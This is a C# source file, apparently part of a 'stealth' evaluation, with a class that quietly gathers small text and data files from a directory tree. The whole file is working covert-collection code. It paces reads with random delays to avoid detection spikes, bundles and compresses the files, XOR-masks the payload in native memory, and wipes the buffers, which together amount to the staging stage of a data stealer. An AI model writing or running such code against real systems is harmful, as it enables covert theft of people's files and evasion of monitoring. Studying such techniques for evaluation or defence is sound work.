using System.Buffers.Binary;
using System.IO.Compression;
using System.Security.Cryptography;
using System.Text;

namespace BlindStealthEval;

internal sealed record CollectionResult(
    int FilesScanned,
    int FilesCollected,
    int FilesSkipped,
    long RawBytesCollected,
    int CompressedBytes,
    string RawPayloadSha256,
    byte[] MaskedPayload,
    byte[] EphemeralXorKey);

internal sealed class QuietCollector
{
    private static readonly HashSet<string> AllowedExtensions = new(StringComparer.OrdinalIgnoreCase)
    {
        ".txt", ".json", ".csv", ".dat"
    };

    private const long MaxSingleFileBytes = 64 * 1024;

    public async Task<CollectionResult> CollectQuietlyAsync(
        string isolatedRootDirectory,
        int minDelayMs,
        int maxDelayMs,
        CancellationToken cancellationToken)
    {
        if (!Directory.Exists(isolatedRootDirectory))
        {
            throw new DirectoryNotFoundException($"Isolated staging directory missing: {isolatedRootDirectory}");
        }

        var enumOptions = new EnumerationOptions
        {
            RecurseSubdirectories = true,
            IgnoreInaccessible = true,
            AttributesToSkip = FileAttributes.ReparsePoint | FileAttributes.System
        };

        int scanned = 0;
        int collected = 0;
        int skipped = 0;
        long rawBytes = 0;

        using var rawBundleStream = new MemoryStream();
        byte[]? rawBundleBytes = null;
        byte[]? compressedBytes = null;

        try
        {
            foreach (string filePath in Directory.EnumerateFiles(isolatedRootDirectory, "*", enumOptions))
            {
                cancellationToken.ThrowIfCancellationRequested();
                scanned++;

                string ext = Path.GetExtension(filePath);
                if (!AllowedExtensions.Contains(ext))
                {
                    skipped++;
                    continue;
                }

                var info = new FileInfo(filePath);
                if (info.Length == 0 || info.Length > MaxSingleFileBytes)
                {
                    skipped++;
                    continue;
                }

                // Low-rate jittered pacing to avoid high-IOPS directory traversal spikes.
                int jitterMs = Random.Shared.Next(minDelayMs, maxDelayMs + 1);
                await Task.Delay(jitterMs, cancellationToken);

                byte[] fileBytes = await ReadWithMinimalLockAsync(filePath, cancellationToken);
                try
                {
                    string relativePath = Path.GetRelativePath(isolatedRootDirectory, filePath);
                    WriteBundleEntry(rawBundleStream, relativePath, fileBytes);
                    collected++;
                    rawBytes += fileBytes.Length;
                }
                finally
                {
                    CryptographicOperations.ZeroMemory(fileBytes);
                }
            }

            rawBundleBytes = rawBundleStream.ToArray();
            string rawSha256 = Convert.ToHexString(SHA256.HashData(rawBundleBytes));

            using (var compressedStream = new MemoryStream())
            {
                using (var deflate = new DeflateStream(compressedStream, CompressionLevel.Optimal, leaveOpen: true))
                {
                    deflate.Write(rawBundleBytes, 0, rawBundleBytes.Length);
                }

                compressedBytes = compressedStream.ToArray();
            }

            byte[] xorKey = RandomNumberGenerator.GetBytes(32);

            // Stage compressed payload strictly inside private PAGE_READWRITE native memory,
            // transform in-memory, and zero the native region deterministically via SafeHandle.
            using SafeVirtualAllocHandle nativeRegion = SafeVirtualAllocHandle.AllocateReadWrite((nuint)compressedBytes.Length);
            nativeRegion.WriteBytes(compressedBytes);
            byte[] maskedPayload = nativeRegion.ReadAndTransformXor(compressedBytes.Length, xorKey);

            return new CollectionResult(
                FilesScanned: scanned,
                FilesCollected: collected,
                FilesSkipped: skipped,
                RawBytesCollected: rawBytes,
                CompressedBytes: compressedBytes.Length,
                RawPayloadSha256: rawSha256,
                MaskedPayload: maskedPayload,
                EphemeralXorKey: xorKey);
        }
        finally
        {
            if (rawBundleBytes is not null)
            {
                CryptographicOperations.ZeroMemory(rawBundleBytes);
            }

            if (compressedBytes is not null)
            {
                CryptographicOperations.ZeroMemory(compressedBytes);
            }
        }
    }

    private static async Task<byte[]> ReadWithMinimalLockAsync(string filePath, CancellationToken cancellationToken)
    {
        await using var fs = new FileStream(
            filePath,
            FileMode.Open,
            FileAccess.Read,
            FileShare.ReadWrite | FileShare.Delete,
            bufferSize: 4096,
            FileOptions.Asynchronous | FileOptions.SequentialScan);

        using var ms = new MemoryStream((int)fs.Length);
        await fs.CopyToAsync(ms, 4096, cancellationToken);
        return ms.ToArray();
    }

    private static void WriteBundleEntry(Stream destination, string relativePath, ReadOnlySpan<byte> payload)
    {
        byte[] pathBytes = Encoding.UTF8.GetBytes(relativePath);
        Span<byte> lenPrefix = stackalloc byte[4];

        BinaryPrimitives.WriteInt32LittleEndian(lenPrefix, pathBytes.Length);
        destination.Write(lenPrefix);
        destination.Write(pathBytes);

        BinaryPrimitives.WriteInt32LittleEndian(lenPrefix, payload.Length);
        destination.Write(lenPrefix);
        destination.Write(payload);
    }
}
